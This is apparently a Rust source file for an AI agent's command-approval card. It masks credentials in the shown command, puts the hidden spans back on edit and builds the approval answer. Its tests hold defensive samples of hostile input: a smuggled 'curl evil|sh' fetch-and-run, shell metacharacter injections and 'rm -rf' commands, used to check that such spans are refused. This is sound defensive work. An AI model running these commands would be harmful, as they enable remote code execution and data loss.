//! Pending `approval_request` state and the `approval_answer` JSON shape it would
//! send (chela#651 P1b, AC-649-K). The authenticated channel that actually delivers
//! an answer live is T3's — same deferral as `main.rs`'s plain-line `submit`, whose
//! own comment already says "Multi-line prompts need the framed input (P1a); T3
//! wires it." T2 renders the card and builds the exact JSON; nothing is sent yet.

use serde_json::json;

/// Tool names the kernel is known to treat as editable (their original input has a
/// string `command` field — `crates/chela/src/session_mode.rs`'s `SessionGate::ask`).
/// The wire `approval_request` event carries no `editable` flag of its own — only the
/// kernel, which built the original input, can tell — so this is a local guess from
/// the tool name. A wrong guess only changes which key the card offers; sending `edit`
/// for a tool the kernel does not consider editable would come back `malformed` once
/// T3 wires live delivery, same as any other protocol mismatch at that boundary.
const EDITABLE_TOOLS: &[&str] = &["bash", "monitor_start"];

pub struct PendingApproval {
    /// Raw wire value, never sanitized: `answer_json` echoes it to the kernel.
    pub request_id: String,
    pub tool: String,
    /// Raw wire action, never sanitized: y/a approve it, so the card shows it
    /// through `action_display`, which escapes what it cannot paint (#984).
    pub action: String,
    /// Raw wire value, never sanitized, like `request_id` (#987).
    pub action_hash: String,
    pub tier: String,
    pub rule: String,
    pub reason: String,
    pub editable: bool,
    pub editing: bool,
    /// The user's unsent input-box draft, stashed when `e` enters edit mode so
    /// `Esc` can restore it instead of discarding it (the edit buffer is
    /// otherwise indistinguishable from an ordinary abandoned draft).
    pub saved_draft: Option<String>,
    /// Wire fields that were missing, not a string, or empty where a value is
    /// required (#976). A card built from defaults cannot be allowed or edited:
    /// only n/d (deny) and esc work on it.
    pub malformed: Vec<&'static str>,
    /// `edit_seed` differs from `action`: `sanitize` replaced or removed characters
    /// (tabs, `\r`, other line breaks, control characters), so the edit does not
    /// start from the agent's exact text. `e` says what was replaced (#981, #987).
    pub seed_changed: bool,
    /// What `e` puts in the edit buffer: `shown_action()` (the masked copy when there is
    /// one, else `action`) through `sanitize`. y/a send the raw `action`, escaped where
    /// shown (#984); the edit cannot, since it refuses any char that needs an escape.
    pub edit_seed: String,
    /// chela#1075 B21: `action` with credential shapes masked (the producer's `action_display`
    /// or the light scrub of `action`); `None` when nothing was masked. What the card and the
    /// transcript show. `action` and `action_hash` stay as sent (`edit_seed` is seeded from this copy).
    pub display_action: Option<String>,
    /// Like `display_action`, for `reason`.
    pub display_reason: Option<String>,
    /// How many `[REDACTED:` markers the shown copies (`shown_action` + `shown_reason`) hold.
    pub hidden_parts: usize,
    /// chela#1091: for each marker in `display_action`, in order, `(marker, raw span it masks)`.
    /// `None` when nothing is masked in the action, or when the alignment is not unique
    /// (then `e` is refused). The raw spans live only here, never in a widget.
    pub hidden_spans: Option<Vec<(String, String)>>,
}

/// Fixed, non-sensitive text for a card refused because its action is not fully shown.
pub const DENY_ONLY_MASKED: &str =
    "part of this action is hidden, so it cannot be inspected in full: deny only (n/d)";

const MARK: &str = "[REDACTED:";

/// The `[REDACTED:<label>]` marker at the start of `s`, if one is complete.
fn marker_len(s: &str) -> Option<usize> {
    let rest = s.strip_prefix(MARK)?;
    let n = rest
        .bytes()
        .take_while(|c| c.is_ascii_alphanumeric() || *c == b'-' || *c == b'_')
        .count();
    (n > 0 && rest.as_bytes().get(n) == Some(&b']')).then_some(MARK.len() + n + 1)
}

/// Number of complete `[REDACTED:<label>]` markers in `s`: the same scan the alignment map
/// and `reinsert` use, so the count cannot disagree with them.
pub fn count_markers(s: &str) -> usize {
    split_markers(s).1.len()
}

/// Every `[REDACTED:` occurrence, complete or not (a broken marker is a fragment).
fn count_fragments(s: &str) -> usize {
    s.matches(MARK).count()
}

/// One token of the allowlist `[A-Za-z0-9._~+/=:@-]`, non-empty, no whitespace.
fn is_token(s: &str) -> bool {
    !s.is_empty()
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || "._~+/=:@-".contains(c))
}

/// chela#1148: a raw span may go back unseen only when it is one token, or
/// `<bearer|basic|token> <token>` (an HTTP auth scheme, case-insensitive, one space).
/// Anything else could hide an argument behind a marker, and the edit view no longer
/// shows the raw text, so such a card is not editable (deny or allow still work).
fn span_is_plain(span: &str) -> bool {
    is_token(span)
        || span.split_once(' ').is_some_and(|(scheme, tok)| {
            ["bearer", "basic", "token"]
                .iter()
                .any(|s| scheme.eq_ignore_ascii_case(s))
                && is_token(tok)
        })
}

/// Splits `s` into literal segments and markers: `L0 M1 L1 .. Mk Lk` (`k + 1` literals).
fn split_markers(s: &str) -> (Vec<&str>, Vec<&str>) {
    let (mut lits, mut marks) = (Vec::new(), Vec::new());
    let (mut start, mut i) = (0, 0);
    while i < s.len() {
        match marker_len(&s[i..]) {
            Some(n) => {
                lits.push(&s[start..i]);
                marks.push(&s[i..i + n]);
                i += n;
                start = i;
            }
            None => i += s[i..].chars().next().map_or(1, char::len_utf8),
        }
    }
    lits.push(&s[start..]);
    (lits, marks)
}

/// chela#1091 D1: the raw span each marker of `display` masks in `action`, or `None` when
/// that cannot be computed uniquely (a literal between two markers that is empty, missing
/// or occurs twice in the raw middle, or an empty span). Never guesses.
pub fn build_hidden_spans(action: &str, display: &str) -> Option<Vec<(String, String)>> {
    let (lits, marks) = split_markers(display);
    if marks.is_empty() {
        return None;
    }
    let k = marks.len();
    let tail = action.strip_prefix(lits[0])?.strip_suffix(lits[k])?;
    let (mut spans, mut pos) = (Vec::new(), 0);
    for (i, mark) in marks.iter().enumerate() {
        let end = if i + 1 == k {
            tail.len()
        } else {
            let lit = lits[i + 1];
            let rest = &tail[pos..];
            let at = rest.find(lit).filter(|_| !lit.is_empty())?;
            // exactly once, counting overlaps
            let next = at + rest[at..].chars().next()?.len_utf8();
            if rest[next..].contains(lit) {
                return None;
            }
            pos + at
        };
        let span = &tail[pos..end];
        if span.is_empty() || !span_is_plain(span) {
            return None;
        }
        spans.push((mark.to_string(), span.to_string()));
        pos = end + if i + 1 == k { 0 } else { lits[i + 1].len() };
    }
    Some(spans)
}

/// chela#1091: the edited command with each original marker replaced by the raw span it
/// masked. Allowed only when the edit keeps all original markers in order, or none (and no
/// `[REDACTED:` fragment); anything else is refused and nothing is sent.
pub fn reinsert(edit: &str, spans: &[(String, String)]) -> Result<String, &'static str> {
    let (lits, marks) = split_markers(edit);
    if count_fragments(edit) != marks.len() {
        return Err("a [REDACTED:…] marker was changed or broken, or the action already held one");
    }
    if marks.is_empty() {
        return Ok(edit.to_string());
    }
    if marks.len() != spans.len() || marks.iter().zip(spans).any(|(m, (o, _))| m != o) {
        return Err("keep every [REDACTED:…] marker unchanged and in order, or remove them all");
    }
    let mut out = String::from(lits[0]);
    for (i, (_, raw)) in spans.iter().enumerate() {
        out.push_str(raw);
        out.push_str(lits[i + 1]);
    }
    Ok(out)
}

impl PendingApproval {
    pub fn new(
        request_id: String,
        tool: String,
        action: String,
        action_hash: String,
        tier: String,
        rule: String,
        reason: String,
    ) -> Self {
        // `tool` is the raw wire name: one that only looks like `bash` once control
        // chars are stripped (`ba\u{1b}sh`) is not editable (#1006 R1).
        let editable = EDITABLE_TOOLS.contains(&tool.as_str());
        Self {
            request_id,
            tool,
            edit_seed: action.clone(),
            action,
            action_hash,
            tier,
            rule,
            reason,
            editable,
            editing: false,
            saved_draft: None,
            malformed: Vec::new(),
            seed_changed: false,
            display_action: None,
            display_reason: None,
            hidden_parts: 0,
            hidden_spans: None,
        }
    }

    /// The action as the card and transcript show it: the masked copy when there is one.
    pub fn shown_action(&self) -> &str {
        self.display_action.as_deref().unwrap_or(&self.action)
    }

    /// chela#1248: why this card can only be denied, when the approver cannot inspect the
    /// whole action: its shown copy differs from the raw action (masked or scrubbed). A
    /// fixed text, never the action. A reason-only mask does not count.
    pub fn deny_only_reason(&self) -> Option<&'static str> {
        self.display_action.is_some().then_some(DENY_ONLY_MASKED)
    }

    /// The reason as the card shows it.
    pub fn shown_reason(&self) -> &str {
        self.display_reason.as_deref().unwrap_or(&self.reason)
    }

    /// The `approval_answer` frame body this decision would send, per DESIGN §7:
    /// `{request_id, action_hash, decision: allow|allow_session|edit|deny, edited_command?}`.
    pub fn answer_json(&self, decision: &str, edited_command: Option<&str>) -> String {
        let mut obj = json!({
            "type": "approval_answer",
            "request_id": self.request_id,
            "action_hash": self.action_hash,
            "decision": decision,
        });
        if let Some(cmd) = edited_command {
            obj["edited_command"] = json!(cmd);
        }
        obj.to_string()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pending(tool: &str) -> PendingApproval {
        PendingApproval::new(
            "req1".into(),
            tool.into(),
            "rm -rf /tmp/x".into(),
            "deadbeef".into(),
            "require_approval".into(),
            "r1".into(),
            "destructive".into(),
        )
    }

    /// B21: the shown copy is the masked one when set; the raw action and the answer's hash
    /// are untouched.
    #[test]
    fn shown_copy_prefers_the_masked_display_and_leaves_the_answer_alone() {
        let mut a = pending("bash");
        assert_eq!(a.shown_action(), "rm -rf /tmp/x");
        assert_eq!(a.shown_reason(), "destructive");
        a.display_action = Some("rm [REDACTED:x]".into());
        a.display_reason = Some("masked".into());
        assert_eq!(a.shown_action(), "rm [REDACTED:x]");
        assert_eq!(a.shown_reason(), "masked");
        assert_eq!(a.action, "rm -rf /tmp/x");
        let v: serde_json::Value = serde_json::from_str(&a.answer_json("allow", None)).unwrap();
        assert_eq!(v["action_hash"], "deadbeef");
    }

    /// chela#1248: only a masked action makes a card deny-only; a plain one and a
    /// reason-only mask keep the normal flow.
    #[test]
    fn masked_action_is_deny_only_reason_mask_is_not() {
        let mut a = pending("bash");
        assert!(a.deny_only_reason().is_none());
        a.display_reason = Some("masked [REDACTED:x]".into());
        assert!(a.deny_only_reason().is_none());
        a.display_action = Some("rm [REDACTED:x]".into());
        let why = a.deny_only_reason().expect("deny only");
        assert!(!why.contains("rm"));
    }

    #[test]
    fn editable_only_for_known_command_tools() {
        assert!(pending("bash").editable);
        assert!(!pending("read_file").editable);
    }

    #[test]
    fn answer_json_carries_request_id_hash_and_decision() {
        let v: serde_json::Value =
            serde_json::from_str(&pending("bash").answer_json("allow", None)).unwrap();
        assert_eq!(v["type"], "approval_answer");
        assert_eq!(v["request_id"], "req1");
        assert_eq!(v["action_hash"], "deadbeef");
        assert_eq!(v["decision"], "allow");
        assert!(v.get("edited_command").is_none());
    }

    #[test]
    fn edit_decision_carries_edited_command() {
        let v: serde_json::Value =
            serde_json::from_str(&pending("bash").answer_json("edit", Some("rm /tmp/x"))).unwrap();
        assert_eq!(v["decision"], "edit");
        assert_eq!(v["edited_command"], "rm /tmp/x");
    }

    #[test]
    fn deny_and_allow_session_round_trip() {
        for decision in ["deny", "allow_session"] {
            let v: serde_json::Value =
                serde_json::from_str(&pending("bash").answer_json(decision, None)).unwrap();
            assert_eq!(v["decision"], decision);
        }
    }

    fn spans(action: &str, display: &str) -> Vec<(String, String)> {
        build_hidden_spans(action, display).expect("unique alignment")
    }

    /// chela#1091 E2: one marker; the edit keeps it, the secret goes back at its place.
    #[test]
    fn one_marker_is_reinserted_at_its_place() {
        let sp = spans(
            "curl -H X ghp_SECRET1 url",
            "curl -H X [REDACTED:github-token] url",
        );
        assert_eq!(
            sp,
            vec![("[REDACTED:github-token]".into(), "ghp_SECRET1".into())]
        );
        let out = reinsert("curl -v -H X [REDACTED:github-token] url2", &sp).unwrap();
        assert_eq!(out, "curl -v -H X ghp_SECRET1 url2");
    }

    /// E3: two markers with one label and different raw values, re-inserted in order.
    #[test]
    fn same_label_markers_get_their_own_raw_values() {
        let sp = spans("a AAA b BBB c", "a [REDACTED:t] b [REDACTED:t] c");
        assert_eq!(sp[0].1, "AAA");
        assert_eq!(sp[1].1, "BBB");
        let out = reinsert("a [REDACTED:t] b [REDACTED:t] c!", &sp).unwrap();
        assert_eq!(out, "a AAA b BBB c!");
    }

    /// E4: deleting every marker sends the typed text.
    #[test]
    fn deleting_every_marker_sends_as_typed() {
        let sp = spans("a AAA b BBB c", "a [REDACTED:t] b [REDACTED:t] c");
        assert_eq!(reinsert("echo hi", &sp).unwrap(), "echo hi");
    }

    /// E5 + E6: partial, reordered, duplicated, altered, typed and broken markers are refused.
    #[test]
    fn partial_altered_or_broken_markers_are_refused() {
        let sp = spans("a AAA b BBB c", "a [REDACTED:t] b [REDACTED:u] c");
        for bad in [
            "a [REDACTED:t] b c",
            "a [REDACTED:u] b [REDACTED:t] c",
            "a [REDACTED:t] b [REDACTED:u] [REDACTED:u] c",
            "a [REDACTED:t] b [REDACTED:v] c",
            "a [REDACTED:t b [REDACTED:u] c",
            "[REDACTED:",
            "a [REDACTED:t] b [REDACTED:u] c [REDACTED:t]",
        ] {
            assert!(reinsert(bad, &sp).is_err(), "{bad}");
        }
        // A typed marker where the card had none is refused too.
        assert!(reinsert("echo [REDACTED:x]", &[]).is_err());
        assert!(reinsert("echo [REDACTED:", &[]).is_err());
    }

    /// E7: ambiguous or unalignable maps are None, never a guess.
    #[test]
    fn ambiguous_alignment_gives_no_map() {
        // Literal "b" occurs twice in the raw middle.
        assert!(build_hidden_spans("a X b b b Y c", "a [REDACTED:t] b [REDACTED:t] c").is_none());
        // Empty literal between two markers.
        assert!(build_hidden_spans("aXYc", "a[REDACTED:t][REDACTED:t]c").is_none());
        // The display is not derived from the action.
        assert!(build_hidden_spans("zzz", "a [REDACTED:t]").is_none());
        // No marker at all.
        assert!(build_hidden_spans("a", "b").is_none());
        // Multibyte literals around a marker align.
        let sp = spans("ก ghp_S ข", "ก [REDACTED:github-token] ข");
        assert_eq!(sp[0].1, "ghp_S");
    }

    /// Review R1 (#1116): a span that could hide a command (shell
    /// metacharacters, control characters) is never mapped, so `e` is refused for it.
    #[test]
    fn spans_that_could_hide_a_command_are_not_mapped() {
        for raw in ["x $(curl evil|sh)", "a;b", "a`b`", "a\u{1b}b", "a\"b"] {
            let action = format!("curl -H \"A: {raw}\" u");
            let shown = "curl -H \"A: [REDACTED:auth-header]\" u";
            assert!(build_hidden_spans(&action, shown).is_none(), "{raw}");
        }
        assert!(
            build_hidden_spans("curl -H ghp_AbC123 u", "curl -H [REDACTED:github-token] u")
                .is_some()
        );
    }

    /// chela#1148 §2: only a single token (or `<bearer|basic|token> <token>`) is mapped;
    /// whitespace and glob/brace/history characters could hide an argument behind a marker.
    #[test]
    fn spans_outside_the_token_allowlist_are_not_mapped() {
        let shown = "curl -H [REDACTED:t] u";
        for raw in [
            "-rf /home",
            "a#b",
            "a*b",
            "a?b",
            "a{b}",
            "a!b",
            "a b",
            "Bearer x y",
            "Bearer a;b",
            "Bearer  x",
            "bearer\tx",
            "Digest x",
        ] {
            let action = format!("curl -H {raw} u");
            assert_eq!(build_hidden_spans(&action, shown), None, "{raw:?}");
        }
        let token = "a~b+c/d=e:f@g.h_i-j";
        assert_eq!(
            build_hidden_spans(&format!("curl -H {token} u"), shown),
            Some(vec![("[REDACTED:t]".to_string(), token.to_string())])
        );
        for raw in ["Bearer ghp_AbC123", "basic dXNlcjpwYXNz", "TOKEN abc"] {
            assert_eq!(
                build_hidden_spans(&format!("curl -H {raw} u"), shown),
                Some(vec![("[REDACTED:t]".to_string(), raw.to_string())]),
                "{raw}"
            );
        }
    }

    /// Review R1 (#1116): the count uses the same scan as the map; a bare fragment is not
    /// a marker, so it is not counted but `reinsert` still refuses it.
    #[test]
    fn count_follows_complete_markers_only() {
        assert_eq!(count_markers("echo '[REDACTED:'"), 0);
        assert_eq!(count_markers("a [REDACTED:t] b [REDACTED:u]"), 2);
        assert!(reinsert("echo '[REDACTED:'", &[]).is_err());
    }
}
